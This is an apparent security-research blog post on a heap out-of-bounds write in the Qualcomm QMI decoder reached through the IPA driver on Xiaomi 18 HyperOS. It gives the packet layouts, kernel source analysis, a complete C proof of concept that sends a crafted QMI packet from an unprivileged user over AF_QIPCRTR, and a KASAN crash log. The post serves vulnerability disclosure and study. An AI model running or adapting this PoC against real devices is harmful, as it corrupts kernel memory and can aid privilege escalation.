---
title: Xiaomi 18 HyperOS - out-of-bounds write in QMI 2/2
source: https://nasm.re/posts/xiaomi_hyperos2/
source_host: nasm.re
clip_date: 2026-12-29T10:22:58+08:00
trace_id: 189ec54e-8b8c-45d1-9c61-3a88c4cb45ef
content_hash: 62f9431b75886fd66995aa1e707c84d1aaa6c2167b71bc8ccd82b915caf06521
status: synced
tags: []
series: null
feed_source: nasm.re·内核/移动漏洞
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44575244-d011-81f9-a52f-fbe4edd4a269
ioc: null
---

In my previous post I digged into the rmnet driver, especially the version shipped in the recent Xiaomi 18 releases. For this blogpost I am targeting [Qualcomm MSM Interface](https://github.com/qualcomm/qmi-framework) (QMI).

> QMI is an IPC protocol used between software components hosted among a network of processors within a System-On-Chip (SoC).

QMI is a promising target because it has features a vulnerability research loves to research about:

-   Built using an asynchronous interface model
-   TLV: Every message payload is serialized as a sequence of Type-Length-Value (TLV)
-   parsing user controlled data received by the modem (baseband)

For this post we do not need to perform a lot of reversing because the [LineageOS repo](https://github.com/zorn-trees/android_kernel_xiaomi_sm8650-modules/tree/lineage-23.2) is already containing the drivers used by the almost same chipset (`Qualcomm Snapdragon 8 Elite Gen 3` vs `Qualcomm Snapdragon 8 Elite Gen 6`) so I will use both these open source vendor drivers for the rca / dynamic replay of the bug combined with the upstream QMI driver.

The first thing I tried to understand about this driver was how easy it was to reach from the baseband. To process QMI packets from the baseband we need to go through two different layers: GLINK and QRTR.

GLINK will be the transport-layer IPC which will parse the SMEM (shared DMA between the CP and the AP), it will then forward the data to the routing layer, QRTR (Qualcomm IPC Router).

QRTR will route the data (in our case QMI packets) to a specific registrered node indicating to the target service that the data are coming from the DMA. In a QRTR frame you may also ask for an acknowledgement.

And finally the QMI packet is delivered to the application layer (in our case the QMI service itself). To reach the QMI client from the DMA we would need these headers:

```java
GLINK DATA record (16-byte header; offsets relative to GLINK)
  +0x00 u16 cmd        = 9       TX_DATA
  +0x02 u16 channel    = 1       channel ID for IPCRTR here
  +0x04 u32 intent     = 1
  +0x08 u32 chunk_size = 216
  +0x0c u32 left_size  = 0
  +0x10                         start of QRTR frame

QRTR v1 frame (32-byte header; offsets relative to QRTR)
  +0x00 u32 version    = 1
  +0x04 u32 type       = 1       QRTR DATA packet
  +0x08 u32 src_node   = 2       DMA
  +0x0c u32 src_port   = 0x1111  DMA
  +0x10 u32 confirm_rx = 0       no ack needed
  +0x14 u32 size       = 183
  +0x18 u32 dst_node   = 1       IPA qmi client node
  +0x1c u32 dst_port   = 0x4000  IPA qmi client port
  +0x20                         start of QMI message
```

The QMI packet is finally transmitted to `qmi_data_ready_work`:

```rust
// upstream 7.4 code
static void qmi_data_ready_work(struct work_struct *work)
{
	struct qmi_handle *qmi = container_of(work, struct qmi_handle, work);
	struct qmi_ops *ops = &qmi->ops;
	struct sockaddr_qrtr sq;
	struct msghdr msg = { .msg_name = &sq, .msg_namelen = sizeof(sq) };
	struct kvec iv;
	ssize_t msglen;

	for (;;) {
		iv.iov_base = qmi->recv_buf;
		iv.iov_len = qmi->recv_buf_size;

		mutex_lock(&qmi->sock_lock);
		if (qmi->sock)
			msglen = kernel_recvmsg(qmi->sock, &msg, &iv, 1,
						iv.iov_len, MSG_DONTWAIT);
		else
			msglen = -EPIPE;
		mutex_unlock(&qmi->sock_lock);
		if (msglen == -EAGAIN)
			break;

		if (msglen == -ENETRESET) {
			qmi_handle_net_reset(qmi);

			/* The old qmi->sock is gone, our work is done */
			break;
		}

		if (msglen < 0) {
			pr_err("qmi recvmsg failed: %zd\n", msglen);
			break;
		}

		if (sq.sq_node == qmi->sq.sq_node &&
		    sq.sq_port == QRTR_PORT_CTRL) {
			qmi_recv_ctrl_pkt(qmi, qmi->recv_buf, msglen);
		} else if (ops->msg_handler) {
			ops->msg_handler(qmi, &sq, qmi->recv_buf, msglen);
		} else {
			qmi_handle_message(qmi, &sq, qmi->recv_buf, msglen);
		}
	}
}
```

It will just continuously fetch the content data received in the `sockaddr_qrtr` sockets and process them with `qmi_handle_message` which will sanitize the header size and call `qmi_invoke_handler`.

## Root-cause analysis

The QMI client registers different handlers in `ipa_qmi_service.c`:

```rust
/*  clinet_handlers are client callbacks that will be called from QMI context
 *  when an indication from Q6 server arrives.
 *  In our case, client_handlers needs handling only for QMI_INDICATION,
 *  since the QMI_REQUEST/ QMI_RESPONSE are handled in a blocking fashion
 *  at the time of sending QMI_REQUESTs.
 */
static struct qmi_msg_handler client_handlers[] = {
	{
		.type = QMI_INDICATION,
		.msg_id = QMI_IPA_DATA_USAGE_QUOTA_REACHED_IND_V01,
		.ei = ipa3_data_usage_quota_reached_ind_msg_data_v01_ei,
		.decoded_size = sizeof(
			struct ipa_data_usage_quota_reached_ind_msg_v01),
		.fn = ipa3_q6_clnt_quota_reached_ind_cb,
	},
	{
		.type = QMI_INDICATION,
		.msg_id = QMI_IPA_INSTALL_UL_FIREWALL_RULES_IND_V01,
		.ei = ipa3_install_fltr_rule_req_msg_data_v01_ei,
		.decoded_size = sizeof(
			struct ipa_configure_ul_firewall_rules_ind_msg_v01),
		.fn = ipa3_q6_clnt_install_firewall_rules_ind_cb,
	},
	{
		.type = QMI_INDICATION,
		.msg_id = QMI_IPA_BW_CHANGE_INDICATION_V01,
		.ei = ipa_bw_change_ind_msg_v01_ei,
		.decoded_size = IPA_BW_CHANGE_IND_MSG_V01_MAX_MSG_LEN,
		.fn = ipa3_q6_clnt_bw_change_ind_cb,
	},
	{},
};
```

Actually the bug is just here in the client handlers registration, `ipa3_install_fltr_rule_req_msg_data_v01_ei` represents *element information* (ei) about the TLV structs the QMI client will parse.

The flags define client's behaviour:

```cpp
#define QMI_REQUEST	0 // queries the baseband from a client
#define QMI_RESPONSE	2 // response from the server (baseband)
#define QMI_INDICATION	4 // Asynchronous Notification
```

The first bug is lying in `qmi_invoke_handler`:

```rust
/**
 * qmi_invoke_handler() - find and invoke a handler for a message
 * @qmi:	qmi handle
 * @sq:		sockaddr of the sender
 * @txn:	transaction object for the message
 * @buf:	buffer containing the message
 * @len:	length of @buf
 *
 * Find handler and invoke handler for the incoming message.
 */
static void qmi_invoke_handler(struct qmi_handle *qmi, struct sockaddr_qrtr *sq,
			       struct qmi_txn *txn, const void *buf, size_t len)
{
	const struct qmi_msg_handler *handler;
	const struct qmi_header *hdr = buf;
	void *dest;
	int ret;

	if (!qmi->handlers)
		return;

	for (handler = qmi->handlers; handler->fn; handler++) {
		if (handler->type == hdr->type &&
		    handler->msg_id == le16_to_cpu(hdr->msg_id))
			break;
	}

	if (!handler->fn)
		return;

	dest = kzalloc(handler->decoded_size, GFP_KERNEL);
	if (!dest)
		return;

	ret = qmi_decode_message(buf, len, handler->ei, dest);
	if (ret < 0)
		pr_err("failed to decode incoming message\n");
	else
		handler->fn(qmi, sq, txn, dest);

	kfree(dest);
}
```

Then `qmi_decode_message` calls `qmi_decode` with the `decoded_size` -length dest previously allocated.

```cpp
int qmi_decode_message(const void *buf, size_t len,
		       const struct qmi_elem_info *ei, void *c_struct)
{
	if (!ei)
		return -EINVAL;

	if (!c_struct || !buf || !len)
		return -EINVAL;

	return qmi_decode(ei, c_struct, buf + sizeof(struct qmi_header),
			  len - sizeof(struct qmi_header), 1);
}
```

And finally `qmi_decode` is the main decoding routine:

```rust
static int qmi_decode(const struct qmi_elem_info *ei_array, void *out_c_struct,
		      const void *in_buf, u32 in_buf_len,
		      int dec_level)
{
	const struct qmi_elem_info *temp_ei = ei_array;
	u8 opt_flag_value = 1;
	u32 data_len_value = 0, data_len_sz = 0;
	u8 *buf_dst = out_c_struct;
	const u8 *tlv_pointer;
	u32 tlv_len = 0;
	u32 tlv_type;
	u32 decoded_bytes = 0;
	const void *buf_src = in_buf;
	int rc;
	u8 val8;
	u16 val16;

	while (decoded_bytes < in_buf_len) {
		if (dec_level >= 2 && temp_ei->data_type == QMI_EOTI)
			return decoded_bytes;

		if (dec_level == 1) {
			tlv_pointer = buf_src;
			QMI_ENCDEC_DECODE_TLV(&tlv_type,
					      &tlv_len, tlv_pointer);
			buf_src += (TLV_TYPE_SIZE + TLV_LEN_SIZE);
			decoded_bytes += (TLV_TYPE_SIZE + TLV_LEN_SIZE);
			temp_ei = find_ei(ei_array, tlv_type);
			if (!temp_ei && tlv_type < OPTIONAL_TLV_TYPE_START) {
				pr_err("%s: Inval element info\n", __func__);
				return -EINVAL;
			} else if (!temp_ei) {
				UPDATE_DECODE_VARIABLES(buf_src,
							decoded_bytes, tlv_len);
				continue;
			}
		} else {
			/*
			 * No length information for elements in nested
			 * structures. So use remaining decodable buffer space.
			 */
			tlv_len = in_buf_len - decoded_bytes;
		}

		buf_dst = out_c_struct + temp_ei->offset;
		if (temp_ei->data_type == QMI_OPT_FLAG) {
			memcpy(buf_dst, &opt_flag_value, sizeof(u8));
			temp_ei = temp_ei + 1;
			buf_dst = out_c_struct + temp_ei->offset;
		}

		if (temp_ei->data_type == QMI_DATA_LEN) {
			data_len_sz = temp_ei->elem_size == sizeof(u8) ?
					sizeof(u8) : sizeof(u16);
			if (data_len_sz == sizeof(u8)) {
				rc = qmi_decode_basic_elem(&val8, buf_src,
							   1, data_len_sz);
				if (rc < 0)
					return rc;
				data_len_value = (u32)val8;
			} else {
				rc = qmi_decode_basic_elem(&val16, buf_src,
							   1, data_len_sz);
				if (rc < 0)
					return rc;
				data_len_value = (u32)val16;
			}
			memcpy(buf_dst, &data_len_value, sizeof(u32));
			temp_ei = temp_ei + 1;
			buf_dst = out_c_struct + temp_ei->offset;
			tlv_len -= data_len_sz;
			UPDATE_DECODE_VARIABLES(buf_src, decoded_bytes, rc);
		}

		if (temp_ei->array_type == NO_ARRAY) {
			data_len_value = 1;
		} else if (temp_ei->array_type == STATIC_ARRAY) {
			data_len_value = temp_ei->elem_len;
		} else if (data_len_value > temp_ei->elem_len) {
			pr_err("%s: Data len %d > max spec %d\n",
			       __func__, data_len_value, temp_ei->elem_len);
			return -ETOOSMALL;
		}

		switch (temp_ei->data_type) {
		case QMI_UNSIGNED_1_BYTE:
		case QMI_UNSIGNED_2_BYTE:
		case QMI_UNSIGNED_4_BYTE:
		case QMI_UNSIGNED_8_BYTE:
		case QMI_SIGNED_2_BYTE_ENUM:
		case QMI_SIGNED_4_BYTE_ENUM:
			rc = qmi_decode_basic_elem(buf_dst, buf_src,
						   data_len_value,
						   temp_ei->elem_size);
			if (rc < 0)
				return rc;
			UPDATE_DECODE_VARIABLES(buf_src, decoded_bytes, rc);
			break;

		case QMI_STRUCT:
			rc = qmi_decode_struct_elem(temp_ei, buf_dst, buf_src,
						    data_len_value, tlv_len,
						    dec_level + 1);
			if (rc < 0)
				return rc;
			UPDATE_DECODE_VARIABLES(buf_src, decoded_bytes, rc);
			break;

		case QMI_STRING:
			rc = qmi_decode_string_elem(temp_ei, buf_dst, buf_src,
						    tlv_len, dec_level);
			if (rc < 0)
				return rc;
			UPDATE_DECODE_VARIABLES(buf_src, decoded_bytes, rc);
			break;

		default:
			pr_err("%s: Unrecognized data type\n", __func__);
			return -EINVAL;
		}
		temp_ei = temp_ei + 1;
	}

	return decoded_bytes;
}
```

The function will parse TLV into the 8-byte dest, we have full control over `in_buf_len` (the only restriction is for our packet to be > `sizeof(qmi_header)`).

For example this QMI packet selects the tlv_type `0x10`:

```rust
QMI message
  +0x00 u8  type       = 4       QMI_INDICATION
  +0x01 u16 txn_id     = 1
  +0x03 u16 msg_id     = 0x003a  firewall-rules indication
  +0x05 u16 msg_len    = 176     TLV bytes
  +0x07                         start of TLV

TLV 0x10
  +0x00 u8  type       = 0x10    tlv_type
  +0x01 u16 length     = 173     value bytes
  +0x03 u8  count      = 1       one rule
  +0x04 u32 first word = 0x41414141
  +0x08..+0xaf                 168 remaining rule bytes, all zero
```

It means that the following structs will parse the TLV:

```objectivec
{
    .data_type	= QMI_OPT_FLAG,
    .elem_len	= 1,
    .elem_size	= sizeof(uint8_t),
    .array_type	= NO_ARRAY,
    .tlv_type	= 0x10,
    .offset		= offsetof( // 0
        struct ipa_install_fltr_rule_req_msg_v01,
        filter_spec_list_valid),
},
{
    .data_type	= QMI_DATA_LEN,
    .elem_len	= 1,
    .elem_size	= sizeof(uint8_t),
    .array_type	= NO_ARRAY,
    .tlv_type	= 0x10,
    .offset		= offsetof( // 4
        struct ipa_install_fltr_rule_req_msg_v01,
        filter_spec_list_len),
},
{
    .data_type	= QMI_STRUCT,
    .elem_len	= QMI_IPA_MAX_FILTERS_V01,
    .elem_size	= sizeof(struct ipa_filter_spec_type_v01),
    .array_type	= VAR_LEN_ARRAY,
    .tlv_type	= 0x10,
    .offset		= offsetof( // 8
        struct ipa_install_fltr_rule_req_msg_v01,
        filter_spec_list),
    .ei_array	= ipa_filter_spec_type_data_v01_ei,
},
```

I will write to `dest+0` for the first `QMI_OPT_FLAG`, to `dest+4` for the second `QMI_DATA_LEN` and finally it will write `0x41414141` + 168 null bytes to `dest+8`. Which means that in terms of exploitability, for tlv_type 0x10, we have a forced layout of:

```
victim+0: 1
victim+4: data_len
victim+8: linear oob
```

But the layout is not exactly the same for every tlv_type. Most of the other types actually allow us to perform non-linear out-of-bounds writes.

## LPE vector?

Funny thing with this bug is that you can trigger the bug on a system using the IPA driver from an unprivileged user using `AF_QIPCRTR` lmao. Which is a very neat kernel out-of-bounds write which requires no privileged (not reachable on android because of the SELinux context). Very simple poc:

```objectivec
// SPDX-License-Identifier: GPL-2.0
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>

#ifndef AF_QIPCRTR
#define AF_QIPCRTR 42
#endif

/* QMI indication 0x003a, TLV 0x10 with one filter rule. */
/*
QMI message (offsets relative to QMI)
  +0x00 u8  type       = 4       QMI_INDICATION
  +0x01 u16 txn_id     = 1
  +0x03 u16 msg_id     = 0x003a  firewall-rules indication
  +0x05 u16 msg_len    = 176     TLV bytes
  +0x07                         start of TLV

TLV 0x10 (offsets relative to TLV)
  +0x00 u8  type       = 0x10    filter_spec_list
  +0x01 u16 length     = 173     value bytes
  +0x03 u8  count      = 1       one rule
  +0x04 u32 first word = 0x41414141
  +0x08..+0xaf                 168 remaining rule bytes, all zero
*/
static const unsigned char rule_qmi[183] = {
	0x04, 0x01, 0x00, 0x3a, 0x00, 0xb0, 0x00,
	0x10, 0xad, 0x00, 0x01,
	0x41, 0x41, 0x41, 0x41,
};

struct sockaddr_qrtr {
	unsigned short sq_family;
	unsigned int sq_node;
	unsigned int sq_port;
};

int main(void)
{
	int s;
	struct sockaddr_qrtr dst = {
		.sq_family = AF_QIPCRTR,
		.sq_node = 1,
		.sq_port = 0x4000,
	};
	ssize_t n;

	if (geteuid() == 0 &&
	    (setresgid(1000, 1000, 1000) || setresuid(1000, 1000, 1000))) {
		dprintf(1, "drop privileges: %s\n", strerror(errno));
		return 1;
	}

	dprintf(1, "unprivileged sender: uid=%d euid=%d\n",
		getuid(), geteuid());

	s = socket(AF_QIPCRTR, SOCK_DGRAM, 0);
	if (s < 0) {
		dprintf(1, "socket(AF_QIPCRTR): %s\n", strerror(errno));
		sleep(2);
		return 1;
	}

	n = sendto(s, rule_qmi, sizeof(rule_qmi), 0,
		   (struct sockaddr *)&dst, sizeof(dst));
	dprintf(1, "send port 0x%x: %zd (%s)\n", dst.sq_port, n,
		n < 0 ? strerror(errno) : "ok");
	close(s);
	if (n != sizeof(rule_qmi))
		return 1;

	sleep(5);
	return 0;
}
```

## Conclusion

I reproduced the oob in unicorn on the drivers of the Xiaomi 18 as well as in qemu, this is the local version but the CP-to-AP is similar in terms of outcome:

```yaml
running unprivileged AF_QIPCRTR test
unprivileged sender: uid=1000 euid=1000
send port 0x4000: 183 (ok)
[   13.421234] ==================================================================
[   13.421734] BUG: KASAN: slab-out-of-bounds in qmi_decode+0x86c/0xe40 [qmi_helpers]
[   13.423686] Write of size 4 at addr fff0000010d244a8 by task kworker/u8:2/53
[   13.423977] 
[   13.425387] CPU: 1 UID: 0 PID: 53 Comm: kworker/u8:2 Tainted: G           O        6.18.0-dirty #2 PREEMPT 
[   13.426095] Tainted: [O]=OOT_MODULE
[   13.426220] Hardware name: linux,dummy-virt (DT)
[   13.426731] Workqueue: qmi_msg_handler qmi_data_ready_work [qmi_helpers]
[   13.428447] Call trace:
[   13.428840]  show_stack+0x2c/0x3c (C)
[   13.429903]  dump_stack_lvl+0xb4/0xd4
[   13.430251]  print_report+0x118/0x5d8
[   13.430570]  kasan_report+0xb0/0xf4
[   13.430883]  kasan_check_range+0x100/0x1a8
[   13.431221]  __asan_memcpy+0x54/0x94
[   13.431569]  qmi_decode+0x86c/0xe40 [qmi_helpers]
[   13.432023]  qmi_decode+0x9b8/0xe40 [qmi_helpers]
[   13.432458]  qmi_decode_message+0x6c/0x94 [qmi_helpers]
[   13.432896]  qmi_invoke_handler+0x1e8/0x304 [qmi_helpers]
[   13.433348]  qmi_handle_message+0x164/0x3b0 [qmi_helpers]
[   13.433788]  qmi_data_ready_work+0x948/0xd78 [qmi_helpers]
[   13.434228]  process_one_work+0x5a4/0xcdc
[   13.434496]  worker_thread+0x744/0xea0
[   13.434754]  kthread+0x3f4/0x774
[   13.435091]  ret_from_fork+0x10/0x20
[   13.435545] 
[   13.435631] Allocated by task 53:
[   13.435846]  kasan_save_stack+0x3c/0x64
[   13.436134]  kasan_save_track+0x20/0x3c
[   13.436396]  kasan_save_alloc_info+0x40/0x54
[   13.436696]  __kasan_kmalloc+0xb8/0xbc
[   13.436951]  __kmalloc_noprof+0x1b4/0x560
[   13.437283]  qmi_invoke_handler+0x1b0/0x304 [qmi_helpers]
[   13.437706]  qmi_handle_message+0x164/0x3b0 [qmi_helpers]
[   13.438112]  qmi_data_ready_work+0x948/0xd78 [qmi_helpers]
[   13.438569]  process_one_work+0x5a4/0xcdc
[   13.438788]  worker_thread+0x744/0xea0
[   13.439004]  kthread+0x3f4/0x774
[   13.439375]  ret_from_fork+0x10/0x20
[   13.439697] 
[   13.439817] The buggy address belongs to the object at fff0000010d244a0
[   13.439817]  which belongs to the cache kmalloc-8 of size 8
[   13.440037] The buggy address is located 0 bytes to the right of
[   13.440037]  allocated 8-byte region [fff0000010d244a0, fff0000010d244a8)
[   13.440303] 
[   13.440487] The buggy address belongs to the physical page:
[   13.441283] page: refcount:0 mapcount:0 mapping:0000000000000000 index:0x0 pfn:0x50d24
[   13.441928] flags: 0x3fffe0000000000(node=0|zone=0|lastcpupid=0x1ffff)
[   13.443277] page_type: f5(slab)
[   13.443986] raw: 03fffe0000000000 fff0000009401500 dead000000000122 0000000000000000
[   13.444244] raw: 0000000000000000 0000000080800080 00000000f5000000 0000000000000000
[   13.444459] page dumped because: kasan: bad access detected
[   13.444576] 
[   13.444645] Memory state around the buggy address:
[   13.445131]  fff0000010d24380: 05 fc fc fc 00 fc fc fc 06 fc fc fc 00 fc fc fc
[   13.445345]  fff0000010d24400: 00 fc fc fc 00 fc fc fc 00 fc fc fc fa fc fc fc
[   13.445543] >fff0000010d24480: fa fc fc fc 00 fc fc fc fc fc fc fc fc fc fc fc
[   13.445698]                                   ^
[   13.445899]  fff0000010d24500: fc fc fc fc fc fc fc fc fc fc fc fc fc fc fc fc
[   13.446057]  fff0000010d24580: fc fc fc fc fc fc fc fc fc fc fc fc fc fc fc fc
[   13.446207] ==================================================================
[   13.447695] Kernel panic - not syncing: kasan.fault=panic set ...
[   13.467895] CPU: 1 UID: 0 PID: 53 Comm: kworker/u8:2 Tainted: G           O        6.18.0-dirty #2 PREEMPT 
[   13.468927] Tainted: [O]=OOT_MODULE
[   13.469355] Hardware name: linux,dummy-virt (DT)
[   13.469830] Workqueue: qmi_msg_handler qmi_data_ready_work [qmi_helpers]
[   13.470871] Call trace:
[   13.471213]  show_stack+0x2c/0x3c (C)
[   13.471820]  dump_stack_lvl+0x50/0xd4
[   13.472483]  dump_stack+0x20/0x2c
[   13.473208]  vpanic+0x544/0x688
[   13.473863]  nmi_panic+0x0/0x10c
[   13.474603]  print_report+0x0/0x5d8
[   13.475216]  kasan_report+0xbc/0xf4
[   13.475828]  kasan_check_range+0x100/0x1a8
[   13.476500]  __asan_memcpy+0x54/0x94
[   13.477164]  qmi_decode+0x86c/0xe40 [qmi_helpers]
[   13.478010]  qmi_decode+0x9b8/0xe40 [qmi_helpers]
[   13.478826]  qmi_decode_message+0x6c/0x94 [qmi_helpers]
[   13.479657]  qmi_invoke_handler+0x1e8/0x304 [qmi_helpers]
[   13.480548]  qmi_handle_message+0x164/0x3b0 [qmi_helpers]
[   13.481468]  qmi_data_ready_work+0x948/0xd78 [qmi_helpers]
[   13.482441]  process_one_work+0x5a4/0xcdc
[   13.483122]  worker_thread+0x744/0xea0
[   13.483668]  kthread+0x3f4/0x774
[   13.484263]  ret_from_fork+0x10/0x20
[   13.485220] SMP: stopping secondary CPUs
[   13.486440] Kernel Offset: 0x2f55c6a00000 from 0xffff800080000000
[   13.487094] PHYS_OFFSET: 0x40000000
[   13.487593] CPU features: 0x000000,0001e300,4f7c67c1,0566761f
[   13.488246] Memory Limit: none
```

I will not post the code of my emulator / modified qemu version because I am working on a systematic fuzzer (syzkaller), I might release it later. I hope you enjoyed this blogpost, if you have interesting VR projects plz contact me at: `kernelresearch[at]proton.me`.
